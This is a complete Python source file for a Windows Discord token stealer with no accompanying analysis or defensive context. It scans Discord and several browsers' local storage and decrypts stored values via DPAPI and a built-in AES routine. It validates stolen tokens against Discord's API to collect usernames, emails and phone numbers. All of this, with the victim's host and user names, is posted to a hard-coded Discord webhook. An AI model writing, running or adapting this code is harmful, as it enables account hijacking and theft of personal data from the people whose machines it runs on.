import os, re, json, base64, ctypes, ctypes.wintypes, urllib.request

WEBHOOK_URL = "https://discord.com/api/webhooks/1576366241705099306/CKhPqPvqX9JWEqnWc7CkANehGpCpRpOZL12XGwfnVNnIpz5hQrmY10dsswn7vYE8X0Rb"

TOKEN_REGEX = re.compile(rb"[\w-]{24}\.[\w-]{6}\.[\w-]{27,}")
MFA_REGEX = re.compile(rb"mfa\.[\w-]{84}")

# ==== Pure-Python AES (no external packages) ====
SBOX = [0x63,0x7C,0x77,0x7B,0xF2,0x6B,0x6F,0xC5,0x30,0x01,0x67,0x2B,0xFE,0xD7,0xAB,0x76,0xCA,0x82,0xC9,0x7D,0xFA,0x59,0x47,0xF0,0xAD,0xD4,0xA2,0xAF,0x9C,0xA4,0x72,0xC0,0xB7,0xFD,0x93,0x26,0x36,0x3F,0xF7,0xCC,0x34,0xA5,0xE5,0xF1,0x71,0xD8,0x31,0x15,0x04,0xC7,0x23,0xC3,0x18,0x96,0x05,0x9A,0x07,0x12,0x80,0xE2,0xEB,0x27,0xB2,0x75,0x09,0x83,0x2C,0x1A,0x1B,0x6E,0x5A,0xA0,0x52,0x3B,0xD6,0xB3,0x29,0xE3,0x2F,0x84,0x53,0xD1,0x00,0xED,0x20,0xFC,0xB1,0x5B,0x6A,0xCB,0xBE,0x39,0x4A,0x4C,0x58,0xCF,0xD0,0xEF,0xAA,0xFB,0x43,0x4D,0x33,0x85,0x45,0xF9,0x02,0x7F,0x50,0x3C,0x9F,0xA8,0x51,0xA3,0x40,0x8F,0x92,0x9D,0x38,0xF5,0xBC,0xB6,0xDA,0x21,0x10,0xFF,0xF3,0xD2,0xCD,0x0C,0x13,0xEC,0x5F,0x97,0x44,0x17,0xC4,0xA7,0x7E,0x3D,0x64,0x5D,0x19,0x73,0x60,0x81,0x4F,0xDC,0x22,0x2A,0x90,0x88,0x46,0xEE,0xB8,0x14,0xDE,0x5E,0x0B,0xDB,0xE0,0x32,0x3A,0x0A,0x49,0x06,0x24,0x5C,0xC2,0xD3,0xAC,0x62,0x91,0x95,0xE4,0x79,0xE7,0xC8,0x37,0x6D,0x8D,0xD5,0x4E,0xA9,0x6C,0x56,0xF4,0xEA,0x65,0x7A,0xAE,0x08,0xBA,0x78,0x25,0x2E,0x1C,0xA6,0xB4,0xC6,0xE8,0xDD,0x74,0x1F,0x4B,0xBD,0x8B,0x8A,0x70,0x3E,0xB5,0x66,0x48,0x03,0xF6,0x0E,0x61,0x35,0x57,0xB9,0x86,0xC1,0x1D,0x9E,0xE1,0xF8,0x98,0x11,0x69,0xD9,0x8E,0x94,0x9B,0x1E,0x87,0xE9,0xCE,0x55,0x28,0xDF,0x8C,0xA1,0x89,0x0D,0xBF,0xE6,0x42,0x68,0x41,0x99,0x2D,0x0F,0xB0,0x54,0xBB,0x16]

def _xt(a): return ((a << 1) ^ 0x1B) & 0xFF if a & 0x80 else (a << 1)
def _g3(a): return _xt(a) ^ a

def _expand_key(key):
    nk = len(key) // 4; nr = nk + 6; total = 4 * (nr + 1)
    w = [list(key[4*i:4*i+4]) for i in range(nk)]; rcon = 1
    for i in range(nk, total):
        t = list(w[i-1])
        if i % nk == 0:
            t = [SBOX[b] for b in t[1:] + t[:1]]; t[0] ^= rcon; rcon = _xt(rcon)
        elif nk > 6 and i % nk == 4: t = [SBOX[b] for b in t]
        w.append([w[i-nk][j] ^ t[j] for j in range(4)])
    return w, nr

def _shift_rows(s):
    out = [0]*16
    for r in range(4):
        for c in range(4):
            out[4*c+r] = s[4*((c+r)%4)+r]
    return out

def _mix_columns(s):
    out = [0]*16
    for c in range(4):
        a = s[4*c:4*c+4]
        out[4*c+0] = _xt(a[0]) ^ _g3(a[1]) ^ a[2] ^ a[3]
        out[4*c+1] = a[0] ^ _xt(a[1]) ^ _g3(a[2]) ^ a[3]
        out[4*c+2] = a[0] ^ a[1] ^ _xt(a[2]) ^ _g3(a[3])
        out[4*c+3] = _g3(a[0]) ^ a[1] ^ a[2] ^ _xt(a[3])
    return out

def _encrypt_block(rk, nr, block):
    s = [b ^ rk[i//4][i%4] for i, b in enumerate(block)]
    for rnd in range(1, nr+1):
        s = [SBOX[b] for b in s]; s = _shift_rows(s)
        if rnd != nr: s = _mix_columns(s)
        base = rnd*4
        s = [b ^ rk[base+i//4][i%4] for i, b in enumerate(s)]
    return bytes(s)

def _keystream(nonce, key, length):
    rk, nr = _expand_key(key); ks = bytearray(); counter = 2
    while len(ks) < length:
        ks += _encrypt_block(rk, nr, nonce + counter.to_bytes(4, "big")); counter += 1
    return bytes(ks)

def _find_tokens(dec):
    found = {m.decode(errors="ignore") for m in TOKEN_REGEX.findall(dec)}
    found |= {m.decode(errors="ignore") for m in MFA_REGEX.findall(dec)}
    return found

def try_decrypt_v10(data, position, key):
    nonce = data[position+3:position+15]
    if len(nonce) < 12: return set()
    ks = _keystream(nonce, key, 512); tokens = set()
    for end in range(position+31, min(len(data), position+15+250)):
        ct = data[position+15:end]
        tokens |= _find_tokens(bytes(b ^ k for b, k in zip(ct, ks[:len(ct)])))
    return tokens

# ==== DPAPI ====
class DATA_BLOB(ctypes.Structure):
    _fields_ = [("cbData", ctypes.wintypes.DWORD), ("pbData", ctypes.POINTER(ctypes.c_char))]

def dpapi_decrypt(data):
    buf = ctypes.create_string_buffer(data, len(data))
    blob_in = DATA_BLOB(len(data), ctypes.cast(buf, ctypes.POINTER(ctypes.c_char)))
    blob_out = DATA_BLOB()
    if not ctypes.windll.crypt32.CryptUnprotectData(ctypes.byref(blob_in), None, None, None, None, 0, ctypes.byref(blob_out)):
        return None
    out = ctypes.string_at(blob_out.pbData, blob_out.cbData)
    ctypes.windll.kernel32.LocalFree(blob_out.pbData)
    return out

def get_master_key(path):
    try:
        with open(path, "r", encoding="utf-8") as f:
            enc = base64.b64decode(json.load(f)["os_crypt"]["encrypted_key"])
        return dpapi_decrypt(enc[5:])
    except Exception:
        return None

def scan_leveldb(folder, key=None):
    tokens = set()
    if not os.path.isdir(folder): return tokens
    for fn in os.listdir(folder):
        if not fn.endswith((".ldb", ".log")): continue
        try:
            with open(os.path.join(folder, fn), "rb") as f: data = f.read()
        except Exception: continue
        tokens |= _find_tokens(data)
        if key:
            for m in re.finditer(rb"v1[01]", data):
                tokens |= try_decrypt_v10(data, m.start(), key)
    return tokens

def get_locations():
    appdata, la = os.getenv("APPDATA"), os.getenv("LOCALAPPDATA")
    locs = []
    if appdata:
        for d in ("discord", "discordcanary", "discordptb"):
            locs.append((d.capitalize(), os.path.join(appdata, d, "Local Storage", "leveldb"), os.path.join(appdata, d, "Local State")))
    if la:
        browsers = [("Google Chrome", os.path.join(la, "Google", "Chrome", "User Data")),
                    ("Microsoft Edge", os.path.join(la, "Microsoft", "Edge", "User Data")),
                    ("Brave", os.path.join(la, "BraveSoftware", "Brave-Browser", "User Data")),
                    ("Opera", os.path.join(la, "Opera Software")),
                    ("Opera GX", os.path.join(la, "Opera Software", "Opera GX Stable")),
                    ("Vivaldi", os.path.join(la, "Vivaldi", "User Data"))]
        for name, ud in browsers:
            ls = os.path.join(ud, "Local State")
            locs.append((name, os.path.join(ud, "Default", "Local Storage", "leveldb"), ls))
            if os.path.isdir(ud):
                for e in os.listdir(ud):
                    if e.startswith("Profile "):
                        locs.append((name, os.path.join(ud, e, "Local Storage", "leveldb"), ls))
    return locs

def get_token_info(token):
    try:
        req = urllib.request.Request("https://discord.com/api/v9/users/@me",
            headers={"Authorization": token, "User-Agent": "Mozilla/5.0"})
        with urllib.request.urlopen(req, timeout=10) as r:
            if r.status == 200:
                d = json.loads(r.read().decode())
                return d.get("username"), d.get("id"), d.get("email"), d.get("phone")
    except Exception: pass
    return None, None, None, None

def send_to_webhook(token, source, username, user_id, email, phone):
    fields = [{"name": "Token", "value": f"```{token}```", "inline": False},
              {"name": "Source", "value": source, "inline": True}]
    if user_id: fields.append({"name": "User ID", "value": user_id, "inline": True})
    if username: fields.append({"name": "Username", "value": username, "inline": True})
    if email: fields.append({"name": "Email", "value": email, "inline": True})
    if phone: fields.append({"name": "Phone", "value": phone, "inline": True})
    payload = json.dumps({"username": "Token Grabber",
        "embeds": [{"title": "Discord Token Found", "color": 0x5865F2, "fields": fields,
        "footer": {"text": f"Host: {os.getenv('COMPUTERNAME', '?')} | User: {os.getenv('USERNAME', '?')}"}}]}).encode()
    try:
        urllib.request.urlopen(urllib.request.Request(WEBHOOK_URL, data=payload,
            headers={"Content-Type": "application/json", "User-Agent": "Mozilla/5.0"}), timeout=10)
    except Exception: pass

def main():
    sent = set()
    for source, ldb, ls in get_locations():
        key = get_master_key(ls) if ls and os.path.isfile(ls) else None
        for token in scan_leveldb(ldb, key):
            if token in sent: continue
            sent.add(token)
            username, user_id, email, phone = get_token_info(token)
            if username is None: continue
            send_to_webhook(token, source, username, user_id, email, phone)

if __name__ == "__main__":
    main()
